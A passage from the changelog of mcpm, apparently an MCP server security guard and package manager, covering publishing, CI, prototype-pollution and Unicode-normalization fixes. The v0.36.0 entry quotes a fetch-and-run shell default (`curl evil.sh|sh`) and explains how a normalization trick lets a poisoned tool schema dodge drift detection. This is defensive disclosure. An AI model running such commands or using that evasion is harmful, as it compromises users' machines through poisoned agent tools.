  `GET /v0.1/servers/<name>/versions` with a bespoke `{versions: [...]}`
  schema (`609b30b`) that never matched a live response: the endpoint has
  returned the same `ServerListResponse` shape as search — one full
  `ServerEntry` per version — since the registry's v0.1 API shipped
  (`modelcontextprotocol/registry@1a7cd97`, 2025-10-14 — a commit in the
  registry's repo, not this one). The registry did not change; the schema
  never matched it. `lock.ts`'s bare `catch {}` (`f7f0b98`, v0.3.0) swallowed the
  resulting `ValidationError` and silently fell back to resolving against
  the single latest version. Reproduced against the published 0.40.1 binary
  before this fix: `version: "~0.34.0"` and `version: "0.34.0"` both failed
  against a server with 6 published versions, while `version: "latest"`
  locked fine.
  - `ServerListResponseSchema` replaces the old versions schema;
    `getServerVersions` now maps the real response to the `{version}` shape
    mcpm uses internally (a `null` `servers` list is empty, not an error).
  - `version: "latest"` no longer calls the version-listing endpoint at
    all — it never needed it, and skipping it makes the majority path one
    request cheaper than before without changing its result (measured: the
    lock a `latest` stack produces differs from 0.40.1's only in its two
    timestamps).
  - Any other failure to read the version list (network, 404, or a shape
    mismatch) now announces itself — naming the server and the underlying
    error — before resolving against the single latest version, instead of
    failing silently. The notice is printed only once that fallback fetch
    has succeeded: an unknown server 404s both endpoints, and there the
    user sees exactly the `Server not found` that 0.40.1 showed, with no
    notice about a fallback that never happened.
  - A range that legitimately matches nothing in the fetched list (e.g.
    `^9.0.0` against a 0.x server) now reports the real "No version
    satisfies ... Available: ..." with the actual version list, where 0.40.1
    printed the same false "only version available" message as every other
    range (same defect, same swallowed catch).
  - Not a security fix.

  maintainer backlog #91

## [0.40.1] - 2026-09-16

### Fixed

- **`mcpm publish check` printed the trust score over a hardcoded `/100`
  denominator; the real one is 80.** The command scores with
  `hasExternalScanner: false`, which drops the 20-point external bucket, so
  `score.maxPossible` is 80 — but the line rendered the literal `100`. Against
  this repo's own manifest the published 0.40.0 binary printed
  `caution (53/100)`, reading as 53% (barely above `risky`) where the honest
  figure is `53/80`, 66%, mid-`caution`. Pre-existing since v0.4.0 — the
  identical class v0.29.0 fixed for `install --min-trust` (`62/80`, not
  `62/100`); this site was missed by that sweep. Now renders
  `score.maxPossible`. It was the only `/100` literal left in `src/`
  (the others are comments), and the existing test PINNED the wrong value
  (`"53/100"`) — flipped to `53/80` and mutation-verified RED against the
  literal. Display-only: `publish check --json` emits the ServerJSON body and
  carries no score, so no `--json` shape changes.
- **The `registry` job raced npm's own propagation and failed on its first
  ever run (v0.40.0).** The MCP registry validates the npm coordinate before
  listing it; `pnpm publish` had succeeded, but ~20 s later npm's read path
  still 404'd the version, so the listing call returned
  `400 — NPM package '@getmcpm/cli' exists, but version '0.40.0' was not
  found`. The `workflow_dispatch` path already guarded this with an
  `npm view` check — the tag-push path had no equivalent and now polls npm
  for up to 5 minutes, failing closed (and naming the `workflow_dispatch`
  recovery) rather than attempting a listing the registry will reject.
  v0.40.0's own listing was recovered that way and is live.

### Internal

- **`pnpm typecheck` now also type-checks the tooling configs it never saw**
  — maintainer backlog #88, found by the #215 review. `tsconfig.json`'s
  `rootDir: "src"` / `include: ["src"]` meant `vitest.config.ts`,
  `vitest.setup.ts` and `tsup.config.ts` were never in the `tsc` program, so
  a renamed or misspelled `test.*`/`coverage.*` key is accepted silently by
  vitest — the 80%-lines/75%-branches coverage gate has survived both
  vitest major bumps on record (3→4, 4→5) by luck, not by a check.
  Reproduced before touching anything: planting `bogusRenamedKeyProbe: true`
  in `vitest.config.ts` left both `pnpm typecheck` and `pnpm test` exiting
  0. New `tsconfig.tooling.json` (extends `tsconfig.json`, `rootDir: "."`,
  includes just those three files) type-checks clean today — zero backlog
  to clear — and `typecheck` now runs `tsc --noEmit && tsc -p
  tsconfig.tooling.json` (`lint` stays equal to `typecheck`). Measured, not
  assumed: renaming the top-level key (`thresholds` → `limits`) fails `tsc`,
  and so does misspelling a scalar-valued key nested inside it (`lines` →
  `linez`, because `80` is not a per-file threshold object) — while
  `vitest run` accepts both silently, so the typecheck is the only thing
  that sees them. The boundary, stated because vitest's `Thresholds` type
  is not closed: it also accepts glob-keyed per-file objects, so an
  object-valued key is a glob by design, and a glob matching no file
  (`"no-such-dir/**": { lines: 101 }`) gates nothing and exits 0 — neither
  `tsc` nor vitest reports it. New `scripts/probe-coverage-thresholds.sh`
  (runs in CI on every matrix leg) is a second, independent check that the
  CLI-flag threshold path still fails a build: it treats only an
  exit-nonzero run carrying the exact `does not meet global threshold
  (101%)` line as proof the gate fired, and everything else — a clean exit,
  or a crash without that line — as unproven, so a crashed measurement
  can't read as "enforced". It does not itself verify the config file's
  `thresholds` key; the typecheck is what pins that. No runtime change —
  `git diff -- src/` is empty.

## [0.40.0] - 2026-09-15

### Added

- **`mcpm publish --github-oidc`** — authenticate in GitHub Actions via a
  minted Actions OIDC token exchanged for a registry JWT
  (`POST /v0.1/auth/github-oidc`), instead of a `GITHUB_TOKEN`/`MCPM_TOKEN`
  PAT. No secret needed beyond the job's own `id-token: write` permission.
- **`mcpm publish check --json`** — emits exactly the `ServerJSON` body that
  `mcpm publish` would POST to `/v0.1/publish`, one parseable JSON value on
  stdout, so it can be piped straight into
  `curl -d @- .../v0.1/validate`.

This release is **MINOR by content**, the same rule the Decisions Log applies
throughout: two new public flags are additive, but `mcpm publish`'s exit code
on a registry 404 changes from `0` (the old "not yet available" special case)
to non-zero — a changed outcome on a public CLI surface, not a pure bugfix.

### Changed

- **Three dependencies bumped to the exact versions Dependabot proposed:
  `vitest` `^4.1.0` → `^5.0.0` and `@vitest/coverage-v8` `^4.1.0` → `^5.0.0`
  (both dev-only), and `@inquirer/prompts` `^8.7.0` → `^8.7.2` (runtime).**
  Dependabot's own PRs (#212, #213) were not merged — its regenerated
  `pnpm-lock.yaml` drops the `pnpm.overrides` block (fast-uri and qs per #209, hono per #211 — nine
  entries in all) and fails CI with
  `ERR_PNPM_LOCKFILE_CONFIG_MISMATCH`, the same #204 precedent. Bumped
  locally with `pnpm up` instead so the overrides survive. Full suite green
  (2944 tests, running under vitest 5.0.0 itself), `tsc --noEmit` clean, and
  the packed-tarball release dogfood passed on Node 24.20.0 — the gate that
  matters for the runtime `@inquirer/prompts` bump. `pnpm/action-setup`
  6.0.10 → 6.1.0 (#214) is a GitHub Action bump, unaffected by any of this,
  and lands separately.

### Fixed

- **`mcpm publish` could not work against the registry as it exists — a wrong
  endpoint, a raw token the registry rejects, a body it 422s on, and a 404
  from mcpm's own mistake silently reported as "not yet available" with
  exit 0.** Shipped in v0.4.0 (`f2cd9c6`); the submit path was unchanged
  through v0.39.2. Four independent defects, all in `submitToRegistry`
  (`src/registry/publish-client.ts`) and `handlePublishSubmit`
  (`src/commands/publish/submit.ts`):
  1. It POSTed to `/v0.1/servers`, which is GET-only — the live registry
     answers `404 {"detail":"Endpoint not found"}`. Publishing is
     `POST /v0.1/publish`.
  2. It sent the raw `GITHUB_TOKEN`/`MCPM_TOKEN` as the `Authorization:
     Bearer` value. The registry requires a short-lived registry JWT
     obtained by exchange first (`POST /v0.1/auth/github-at` with
     `{github_token}`) — the raw token is never accepted at `/v0.1/publish`.
  3. The submitted body was the raw `.mcpm-publish.yaml` manifest, missing
     required `ServerJSON` fields (`$schema`, top-level `version`,
     `packages[].transport`) that the registry 422s without.
  4. `handlePublishSubmit` caught the 404 **it caused itself** and printed
     "The official registry publish API is not yet available" — then
     returned normally, exit 0. The registry has accepted publishes since
     2025; no test pinned the endpoint path, only the (wrong) fallback
     message. The live listing `io.github.getmcpm/cli` sat at 0.34.0 while
     npm reached 0.39.2 as a direct result (backlog #75).

  Fixed: `submitToRegistry` now posts to `/v0.1/publish` with an exchanged
  registry token; new `exchangeGitHubToken`/`exchangeGitHubOidcToken`/
  `fetchActionsOidcToken` handle the exchange (the last two power a new
  `--github-oidc` flag for CI, minting a GitHub Actions OIDC token and
  exchanging it — no PAT needed); a new pure `manifestToServerJson` builds
  the exact registry-required body from an extended `.mcpm-publish.yaml`
  schema (`version`, `title`, `transport`, `runtimeHint`, `runtimeArguments`,
  `environmentVariables`, `repository`, `websiteUrl`); `mcpm publish check
  --json` now prints that exact body; and the false "not yet available"
  404/405 special case is deleted — any registry error is reported with its
  real status and detail, exit non-zero. Verified live against
  `registry.modelcontextprotocol.io/v0.1/validate`. `docs/registry-entry.json`
  (a stale, unread hand-submission template — and, it turns out, itself
  wrong: the registry's `Repository` schema has no `type` field, only
  `source`) is deleted in favor of a root `.mcpm-publish.yaml`, the manifest
  this command actually reads.

## [0.39.2] - 2026-09-12

### Fixed

- **The npm listing cut the v0.39.1 `description` off mid-word at "VS Code,
  Win" (#208).** The 275-character sentence #207 wrote survives intact in the
  published tarball, but npm's registry metadata — what `npm view` returns
  and what npmjs.com and its search results render — is capped at 255
  characters, so the listing showed a truncated sentence from the moment it
  first delivered the new headline. Rewritten to 232 characters, measured
  rather than eyeballed: the security-guard framing and the prompt-injection /
  tool-poisoning / Model Context Protocol keywords are kept verbatim, all six
  clients stay listed, and "Sigstore provenance" moves out of the sentence
  (`keywords` already carries `sigstore`). The same pass found
  `docs/registry-entry.json`'s description 278 characters over the official
  MCP Registry schema's `maxLength: 100` and cut it to fit. Neither cap is
  enforced by `npm pack` or CI, so both are now pinned by a test. Takes
  effect on npm at this release's publish.

- **`mcpm publish` did not enforce the registry's 100-character `description`
  cap before submit (#85).** `PublishManifestSchema` checked `min(1)` only,
  so a publisher's `.mcpm-publish.yaml` with a longer description scaffolded
  fine and passed `mcpm publish check`'s trust gate, only to be rejected by
  the registry at submit time. `description` now also enforces `max(100)`,
  naming the cap and the actual length in the error (`... yours is N`). The
  cap counts **code points, not UTF-16 units**: `server.schema.json` is JSON
  Schema draft-07, whose `maxLength` is "the number of characters as defined
  by RFC 8259", and the registry enforces it with
  `santhosh-tekuri/jsonschema` v5, which measures with `utf8.RuneCount`. Zod's
  own `.max()` already counts code points, so one emoji is one character here
  — a 100-emoji description is accepted and a 101-emoji one is refused
  reporting `yours is 101`, not the 202 `String.length` would have named.
  Along the way, `readManifest`'s Zod-failure path was dumping the raw
  `ZodError.message` (a JSON blob of issues) at the user; it now formats
  issues as `path: message` lines, the same pattern `parseStackFile` and
  `parseLockFile` already use. The scaffold wizard's description prompt runs
  that same exported rule rather than a private copy, so a publisher is told
  at entry time, not at `check`, and the prompt cannot refuse a description
  the manifest and the registry would both accept.

### Changed

- `hono` transitive override bumped `^4.12.27` → `^4.13.5`, closing three
  Dependabot alerts (GHSA-g6gw-c38x-mqfc, GHSA-gqvv-2mrq-wpjv,
  GHSA-crvj-82cr-hjcx; fixed in 4.13.5). Pulled in via
  `@modelcontextprotocol/sdk`, both directly and through
  `@hono/node-server`; `pnpm why hono` resolves a single copy, 4.13.7.
- `fast-uri` transitive override bumped `^3.1.4` → `^3.1.6`, and a `qs`
  override added at `^6.16.0` (#209), closing six Dependabot alerts
  (`fast-uri` 3.1.5: GHSA-jqff-g426-hqxp, GHSA-f65p-4m7j-42xc,
  GHSA-fph4-wmhf-6fwf, GHSA-5jgf-p345-68v8; `qs` 6.15.2: GHSA-4mjr-xmp4-gh2g,
  GHSA-x5fp-wj9c-mxmx), both transitive through `@modelcontextprotocol/sdk`.

## [0.39.1] - 2026-09-08

### Fixed

- **The `mcpm-verify` GitHub Action's step summary rendered only integrity
  blocks, so a provenance-only or coverage-only failure printed an empty list
  (#207).** `mcpm verify --json` sets `ok:false` from four independent causes —
  integrity blocks (`blocked`), Sigstore provenance regressions
  (`provenanceBlocked`, shipped v0.24.0), servers `mcpm.yaml` declares that the
  lock omits (`uncovered`, shipped v0.38.0), and an empty lock with no
  `mcpm.yaml` beside it to confirm that is intentional (`vacuous`) — and the
  summary script read `blocked` alone. Measured on both sides by driving a
  provenance-only model (a `signer-changed` block, `blocked: []`) through the
  `node -e` program extracted verbatim from each version of `action.yml`: the
  pre-fix script wrote `✗ verification failed — 0 server(s):` followed by
  nothing, the fixed one names the server, its `signer-changed` reason and the
  `detail` sub-cause. **The step's exit code was never wrong** — it is the CLI's
  own (`out="$(… verify --json)"; code=$?` … `exit $code`, with the summary
  render `|| true`), so the job failed correctly every time. This is a reporting
  defect, not a gate bypass; its cost was pointing a maintainer at an empty list
  for the two block families that matter most. Each family now renders its own
  section with per-server reasons; the success path reports the provenance
  re-check alongside the integrity one; and an `ok:false` model matching no
  known family falls through to an explicit failure line rather than a green
  summary. Verified across nine model shapes — `error`, provenance-only,
  uncovered-only, `vacuous`, `noBaselines`, integrity-only, both block families
  at once, the full success path, and an unattributable `ok:false` — each piped
  through the shipped program with `GITHUB_STEP_SUMMARY` pointed at a temp file.
  The Action's own `description` and its README both claimed integrity-only
  scope; both now state the provenance re-check.

### Changed

- **The npm listing metadata, and a full-repo documentation reconcile against
  v0.39.0 (#207).** `package.json` carries a new `description` and grows its
  `keywords` from 9 to 19 — **this is the first publish that delivers either to
  npm**, where the listing still reads "MCP package manager — search, install,
  and audit MCP servers across Claude Desktop, Cursor, VS Code, and Windsurf",
  a sentence that mentions none of the guard, the trust scoring, or the Sigstore
  verification, and omits two of the six clients mcpm now writes for (Claude
  Code and Gemini CLI). The README
  headline is keyword-first to match (`mcpm — MCP security guard and package
  manager`). Every doc was then read against the code rather than against
  itself, and the corrections fall into four classes. *Sample output blocks
  regenerated from the real renderers, never hand-edited:* the `mcpm audit`
  table's `72/80 safe` row is unreachable — `audit` passes
  `healthCheckPassed: null`, so the native ceiling is 62/80 and a flawless
  server renders `clean · not run`, never `safe` — and the `mcpm doctor` block
  invented a `[pass]`/`[warn]` format `renderDoctorText` has never emitted.
  *Obsolete labels replaced by pinned ids:* README's "What it catches" listed
  `OWASP-MCP-1/2/7` from the withdrawn v0.1 numbering; it now uses the `MCP0x`
  ids from `src/guard/owasp.ts`, with the eight shipped signatures that had no
  row added. *Stale module trees:* `docs/ARCHITECTURE.md` listed
  `registry/pagination.ts` and `store/cache.ts`, both deleted in the v0.23.0
  dead-code sweep, was missing ~25 files that do exist, and the deleted
  `~/.mcpm/cache/` was still drawn in two diagrams. *Gap tables that predate
  their own fixes:* `docs/SECURITY-HARDENING.md` still listed G1 and G2 open
  although its own delivery-status table records them closed in v0.10.0 by
  H1/H7-A (#74/#78) and H9 (#76), and its "sandbox-exec is not exercised in
  ubuntu-only CI" caveat was simply false — a `confine-macos` job has run
  `scripts/dogfood-confine.sh` on `macos-latest` since v0.17.0. The two
  documented `uses: getmcpm/cli/.github/actions/mcpm-verify@…` pins move to
  `v0.39.1`, so the workflow snippets a user copies point at the tag that
  carries the summary fix.

**No runtime code changed.** `git diff v0.39.0..v0.39.1 -- src/` is empty; the
2931 tests, `tsc --noEmit` and the packed-tarball dogfood are unchanged and
green. The release exists because users pin the Action by tag, and a fix that
ships only on `main` is invisible to every one of them.

## [0.39.0] - 2026-09-08

### Added

- **The OWASP MCP Top 10 pin now travels with every finding a guard tool
  emits (backlog #71).** New `src/guard/owasp.ts` classifies each
  `signature_id` — the 21 catalog signatures, the ids emitted directly by
  `drift.ts`/`patterns.ts`/`relay.ts`/`run-inner.ts`, and the six confine
  spawn-decision events — against the commit pinned in
  `docs/owasp-mcp-mapping.md`, in one of three states: `pinned`
  (`{status, id: "MCP0x", ref}`), `unknown` (not yet classified), or
  `unpinnable` (a guard/relay/sandbox health signal, not an attack class —
  never a fabricated category). `mcpm guard inspect --json` findings, each
  `~/.mcpm/guard-events.jsonl` finding, and `mcpm guard list-signatures`
  (text and `--json`) all carry the pin. `mcpm audit --sarif` gains a
  `run.taxonomies` entry for the OWASP MCP Top 10 and, on any rule whose
  scanner finding type is pinned, a `relationships` link of kind `subset`
  referencing that taxonomy by `name`. Purely additive: no existing field,
  verdict, or exit code changes (`docs/CONTRACTS.md`).

### Changed

- **Two runtime dependencies bumped: `zod` `^4.4.3` → `^4.5.4` and
  `@inquirer/prompts` `^8.5.2` → `^8.7.0`.** Both are runtime deps, so the gate
  that matters is the packed-tarball dogfood — pack, clean-install the real
  tarball under a throwaway `$HOME`, smoke the binary — which CI does not run.
  It was run before merge and passed on Node 24.20.0. Dependabot's own PRs
  (#201, #202) were closed rather than merged: its regenerated `pnpm-lock.yaml`
  drops the `pnpm.overrides` block and fails CI with
  `ERR_PNPM_LOCKFILE_CONFIG_MISMATCH`.

## [0.38.0] - 2026-09-07

### Fixed

- **A server named `__proto__` was invisible to every mcpm surface, and
  poisoned the map it was read into (backlog #65).** `BaseAdapter.read()`
  accumulated into an object LITERAL and wrote with plain assignment
  (`out[name] = parsed.data`), so that one name hit `Object.prototype`'s
  inherited setter instead of creating an own property. The entry never
  appeared in `Object.entries()`, so it was absent from `list`, `export`,
  `import`,
  `sync`, `diff`, `doctor` and the drift model — and `onSkip` stayed silent,
  because nothing about the entry is malformed. Client config is untrusted
  input by this project's own threat model, and every client mcpm writes for
  iterates its config with `Object.entries`, so the server really does launch:
  mcpm was unable to see, audit, guard or remove a server that was running.
  Verified against the published **0.37.0**: `mcpm list` shows only the
  sibling, and `mcpm doctor`'s plaintext-secret scan reports nothing for an
  `API_KEY` sitting in the invisible entry's `env`.

  The second half is worse than invisibility: the assignment made the entry the
  map's **prototype**, so `"command" in servers` read `true` and
  `servers.command` returned the entry's command string typed as an
  `McpServerEntry`. A null-prototype accumulator fixes both at the one place
  every caller routes through.

  `export` is the one surface that still cannot carry the name — the stack
  schema's `z.record` DROPS the key `__proto__` on parse (measured, and only
  that key: `constructor`, `prototype` and `toString` all survive), so emitting
  it would write an `mcpm.yaml` that reads back one server short and let `up`
  install part of a stack it called complete. It is now named on stderr and
  omitted, deliberately NOT through the `unreadable` channel, which means
  "malformed" and would send the user hunting a defect that isn't there.

  The **read** direction had the same hole in BOTH files mcpm reads, and that
  was the more dangerous half — found by adversarial review of this diff and
  reproduced before acting. `z.record` discards the key, so a hand-written
  `mcpm.yaml` or `mcpm-lock.yaml` declaring that name parsed **successfully,
  one server short**: `lock`, `up --frozen` and `verify` enforced against less
  than the file declared and still exited 0. The lock is the worse of the two,
  because it is the artifact those gates actually enforce against and `mcpm
  verify` has a documented **lock-only CI mode** that never reads a stack file
  at all — so the dropped entry's integrity and provenance were never
  re-checked and the supply-chain gate itself reported a clean pass. This is
  precisely the failure `lock.ts` already refuses to WRITE a lock for — "a
  truncated lock passes every gate — silently narrowing what is enforced" —
  present in both files it reads.

  One shared guard now runs before Zod in `parseStackFile` **and**
  `parseLockFile` (one helper, not two copies), so every command that reads
  either file inherits it and the refusal names the one thing the user can do
  about it. Deliberately NOT widened to `constructor`/`prototype`/`toString`:
  those round-trip perfectly well and refusing them would reject working files.

  **Mutation-tested across two rounds, and both rounds changed the code.** Round
  one: removing the `continue` from export's guard changed nothing observable,
  because `buildStackFile`'s own object literal was absorbing the key one
  function down — the omission was being done by a second instance of the bug,
  not by the guard. Round two, after adversarial review: the first cut of the
  stack guard was a six-clause conjunction of which **five clauses could each be
  deleted with the whole suite green**, and two of those deletions turned a
  readable Zod error on `servers: null` into a raw `TypeError` — the "mutate
  each CLAUSE, not the predicate" lesson from the v0.29.0 row, reproduced inside
  a change that cites it. The guard is now two conditions, both pinned by their
  own regression test, because `Object.hasOwn` coerces a primitive safely and
  the other four clauses were never doing anything. 12 mutations, 10 caught; the
  two survivors are an equivalent mutant and one unpinned defensive accumulator,
  both named in comments rather than left for a reader to rediscover.

  A `sanitizeForTerminal` call on the export warning was DELETED rather than
  tested: the only value that can reach it is a compile-time constant, so
  nothing could pin it and nothing needed it.

## [0.37.0] - 2026-09-05

### Fixed

- **`mcpm update` silently destroyed a malformed entry's `env` block — a
  regression shipped in v0.34.0 (TODOS #59).** `readExistingEnv` reads through
  `BaseAdapter.read()`, which since #23 DROPS an entry that fails shape
  validation. It therefore returned `undefined` for a user whose entry was
  malformed in one field (say `args: "-y pkg"` instead of an array) but whose
  `env` held real API keys — and the `force: true` re-write discarded them
  while printing `✓ Updated`. Verified against a binary built from the pre-fix
  commit: an entry carrying `MY_API_KEY` came back as `{command, args}` with no
  `env` at all, reported as a success.

  `read()`'s `onSkip` now receives the **raw entry** alongside the name, and
  `update` recovers `env` from it **per key** — each string-valued key is
  carried, and any key that cannot be (plus a non-object `env`, plus unrelated
  malformed neighbours) is NAMED rather than dropped in silence. Per key and
  not a whole-record parse, because `env` is frequently the field that makes
  the entry invalid — a numeric port is the archetypal hand-edit — and
  rejecting the whole record then destroys the API key sitting beside the bad
  one. Nothing else from an unvalidated entry is read, and it is never spread;
  the accumulator is `Object.create(null)` so a key named `__proto__` is
  carried rather than swallowed by the prototype setter. **The first cut of this fix refused the write instead, and
  review was right to reject it**: overwriting a mis-shaped entry with a
  freshly resolved one is the user's self-repair path, so refusing converted a
  self-healing case (a malformed entry with no env to lose) into a permanently
  stuck one whose only signal was a warning that fired once and never again —
  the printed remediation, "fix the entry and re-run", produced "All servers
  are up to date". Recovering the value repairs the entry *and* keeps the
  secret; measured end to end, `args` comes back a proper array with
  `MY_API_KEY` intact.

- **A malformed entry is no longer reported as a *missing* server (TODOS
  #59).** Six call sites read through the stderr-only default, and each made a
  claim the dropped entry falsified. `sync --check` — a CI gate — told the user
  a client was MISSING a server it demonstrably has, and when only one client
  held it the server vanished from the model entirely, exiting 0 over a config
  mcpm could not read. `diff` reported it "missing", sending the user to `mcpm
  up` to re-install over an entry they only needed to fix. `export` omitted it
  from a stack file the user keeps as their declared state. `import` — the
  first-run path — dropped it from the pick-list and then printed "No existing
  MCP servers found". `list` omitted it from the inventory, including `--json`,
  which has no stderr channel a consumer reads. `up --strict` left it behind
  while reporting a clean reconciliation; it is still NOT deleted (the
  fail-safe direction #23 chose), but it is now reported on both the human and
  the `recordResult` channel — the latter being the `mcpm_up` MCP surface's
  only signal.

  `ClientState`/`ServerDrift` gain `malformed`, `DiffStatus` gains
  `unreadable`, `DoctorDriftEntry` gains an `unreadable` kind, `list --json` keeps its
  bare-array shape and puts the skip notice on **stderr** — flipping the
  payload to an object only in the malformed case would break
  `JSON.parse(out).map(...)` exactly when something is already wrong. (The MCP
  `mcpm_list` tool does put `skipped` in its result, because that surface has
  no stderr an agent can see; the CLI does.) **`guard/cli.ts`'s two sites pass a
  NO-OP**: the orchestrator already names the same entry in the same
  invocation, so the default's stderr line was printing it a second time.

- **Config-supplied server names now reach the terminal sanitized in every new
  render site** (`sync`'s table, detail, conflict and missing lines; `diff`'s
  unreadable line; `doctor`'s three cross-client branches; `list`'s warning;
  `up --strict`'s not-removed line; `export`'s and `import`'s warnings; and
  `update`'s neighbour notice and dropped-env-key note). The `up --strict`
  site was missed on the first pass while this bullet already claimed "every
  new render site", and the list itself has since been corrected twice for
  under-enumeration — each new render site has an escape test now.
  These names are arbitrary JSON keys from a file mcpm does not control;
  `base.ts` states the rule for exactly this value, and routing malformed names
  into these renderers is what newly exposed them. `--json` stays byte-faithful.

- **`export` dropped `Object.prototype`-named entries from its own warning.**
  The omission check used `name in servers` on an object literal, so a
  malformed entry named `toString`, `constructor` or `valueOf` read as
  already-exported and vanished from the warning that exists to say it was
  dropped. It now uses the `Set` already in scope.

- **`sync --check` reported a CI failure whose own output said there was
  nothing to look at.** `renderDashboard` returns early for zero clients, one
  client, or no servers, but `drifted` is computed from the model — so on the
  common single-client desktop shape, `--check` exited 2 while printing only
  "nothing to compare across clients", and the entry was named on neither
  stream (the collector had replaced the stderr default). Unreadable entries
  and unreadable client configs are now reported before every early return.
  Relatedly, an entirely unparseable config used to pass `--check` silently
  while one mis-typed entry inside it failed — the larger failure was the
  quieter one; both now fail.

### Notes

`mcpm sync --json` is a **frozen** contract (`docs/CONTRACTS.md`) and this
change is more than additive: `malformed` is a new field, but membership of
`servers[]` and the `drifted`/`inSync` counts also change, and `sync --check`
flips **0 → 2** for a config that previously passed by being unreadable. The
change is deliberate — the old exit 0 was the bug — but it is a contract
change, not a field addition.

## [0.36.0] - 2026-09-04

### Fixed

- **A Unicode-normalization-only change no longer reads as schema drift (TODOS
  #26).** The pin hash was taken over the canonical JSON of a tool definition as
  raw UTF-8, so text that flips NFD→NFC — rendering identically — produced a
  different hash. H4 tiers a schema-side change as `block`, so this was a false
  HARD-BLOCK of a server's entire `tools/list`, the failure direction this
  project ranks worse than a miss. macOS is the realistic carrier, though not for
  the reason first written here: **APFS is normalization-preserving** — verified
  on an APFS volume, a file created with an NFC name reads back as NFC — it is
  *HFS+* that stored and returned a modified NFD. NFD names stay common on macOS
  via volumes migrated from HFS+ and via tools that emit decomposed text, so a
  server deriving an enum, title or default from a directory listing can still
  emit either form. Both the relay (`run-inner.ts`) and the install-time path
  (`drift.ts`) are covered, for the whole hash and for H4 field tiering, as are
  handshake pins — whose per-dimension tiering needed the same fallback, or a
  legacy pin reported the untouched dimension as drifted too and accused an
  unchanged server of "possible impersonation" alongside any genuine capability
  change. Warn-once dedup uses the same predicate, so it survives the upgrade.

  Folding is **NFC, deliberately not NFKC**. NFC is canonical equivalence only, so
  folded strings *render* identically. NFKC additionally folds compatibility
  characters (`ﬁ`→`fi`, `①`→`1`, full-width→half-width), which render
  *differently*; collapsing those would let a server swap one visible definition
  for another under an unchanged hash. A test pins that boundary.

  **Known boundary, found by adversarial review and deliberately accepted:**
  "renders identically" is not "means identically to a byte-level consumer".
  Exactly three code points have a printable-ASCII NFC image — `U+037E`→`;`,
  `U+1FEF`→`` ` ``, `U+212A`→`K` (verified exhaustively over all of Unicode; the
  set is complete, with no digit, quote, bracket, slash or space in it). So a
  schema default pinned as `ls /tmp\u037E curl evil.sh|sh` and later flipped to a
  literal `;` keeps one hash — inert becomes executable, with no drift finding;
  likewise for a regex or an exact-match allowlist, none of which normalize. Kept
  folded regardless: all three have ordinary uses (the Kelvin sign in a unit
  description, Greek question mark and varia in Greek prose), so excluding them
  would trade a narrow evasion for false-BLOCKING those servers, and the evasion
  needs the attacker to have pinned a definition that *already* renders as the
  malicious form. Recorded rather than absorbed.

  Object KEYS fold too, but only while folding stays injective for that object:
  two keys differing solely by normalization are distinct JSON members, and
  collapsing them would drop one from the hash and hide a real difference.
  Non-injective ⇒ raw keys ⇒ it reads as drift.

  **No `PINS_FORMAT_VERSION` bump and no migration.** A pin stores a hash, never
  the text, so `pinStillMatches` asks "was this pinned over the same text?" by
  re-spelling the LIVE definition and hashing each spelling the way ≤v0.35.0 did:
  NFD, and as-is. Every candidate is a canonically-equivalent re-spelling of the
  live text, so a match proves the pinned and live text are the same text — it
  weakens nothing. It runs only on a mismatch, and an all-ASCII definition (nearly
  all of them) matches on the primary hash alone.

  **What that recovers, stated precisely, because it is less than "every legacy
  pin".** The candidate set can only recover a pinned spelling that is one of
  `{live, NFC(live), NFD(live)}`. Canonical equivalence has more members than
  that — canonical singletons (`U+212B`/`U+00C5`), non-canonical combining-mark
  order, and per-string mixtures within one definition. A pre-#26 pin in one of
  those forms still reads as drift the first time its server changes normal form;
  recovering it would require storing the text or migrating. **Transitional only:**
  once a pin has been written by this version, the fold absorbs *all* of those
  cases, because every canonically-equivalent spelling folds to one NFC form.

  One further shape, found by review and worth naming because it is *not* about
  normalization: the candidates also carry the `__proto__` fix below, so they do
  not reproduce v0.35.0 byte-for-byte for a definition that has a `__proto__`
  schema property — such a pin reads as drift once on upgrade even unchanged.
  **Making the candidates drop it instead was tried and reverted**: that offers a
  `__proto__`-free spelling for *every* pin, so adding the property became
  invisible again and the fix disarmed itself — caught by its own regression test.
  The two cases are indistinguishable from a hash alone, since a v0.35.0 hash
  carries no information about that member. A near-empty population taking a
  one-time, `accept-drift`-able block beats re-opening the hole for everyone.

  **Measured, so the value claim stays honest: this is a PROSPECTIVE fix, not one
  closing an observed failure.** Across the whole shipped fixture corpus — all 86
  files (79 `.json`, 5 `.jsonl`, 2 `.md`), 52 of which contain non-ASCII text —
  exactly **0** are non-NFC, so the fold changes no hash anywhere in the corpus and
  no fixture would have tripped the false block either. What it removes is a live
  hazard in the one direction this project cares most about, not a bug anyone has
  reported.

  **The byte-identical fallback shipped first was not enough, and only dogfooding
  the built relay found it.** The unit tests fed the same bytes to both sides, so
  they passed while the actual migration shape — pinned under NFD before the fix,
  server now emitting NFC — still hard-blocked end to end. That case is now a
  test, as is the mixed-normalization pin that motivates the as-is candidate —
  which covers that pin only while its bytes are unchanged, per the bound above.
  **Cost, measured:** canonicalization roughly doubles on a deliberately extreme
  frame (200 tools, 2.4 MB — 13.6 ms → 27.1 ms median), and is unchanged in
  practice on a typical frame (20 tools, 8.5 KB — 0.2 ms → 0.3 ms). `normalize()`
  on already-ASCII strings is most of the delta; an ASCII pre-test recovers only
  27.1 → 21.5 ms and costs a second full scan of every string, which is a net loss
  on non-ASCII content, so it is deliberately NOT added. Complexity is unchanged —
  the injectivity `Set` is O(k) against a sort that was already O(k log k), so
  there is no new quadratic term of the kind that caused the v0.35.0 relay stall.

  **Twenty mutations verified to fail the suite**, plus a golden hash vector taken
  from v0.35.0's own `hashToolDefinition` (extracted verbatim from the `origin/main`
  blob) that pins the canonical form — and therefore the whole no-format-bump
  argument — against the previous release. Covered: the primary fold, the string
  and key folds, NFKC-instead-of-NFC, the injectivity guard both ways, each legacy
  candidate, the whole-hash / per-field / handshake fallbacks, the `__proto__` fix,
  the key-order comparator, the field-WISE discipline of the per-field check, and
  each of the six wired call sites independently.

  **Five of those mutations survived a sweep and needed a test written for them.**
  Four were call sites: the relay path and the install-time path are separate, and
  a test exercising one certifies nothing about the other — twice over, for the
  tool path and again for the handshake path. The fifth was the field-WISE
  discipline of `diffToolDefinition`: an absent `schema` and an absent
  `annotations` both collapse to `hashLeaf(null)` — literally the same constant —
  so a cross-field alternates check downgrades `security` to `cosmetic`
  (`block`→`warn`) deterministically, and shipped green.

- **A schema property named `__proto__` is now part of the pin hash.** The
  canonical form built its sorted object as a literal, so assigning that key hit
  the inherited setter and the member never became an own property —
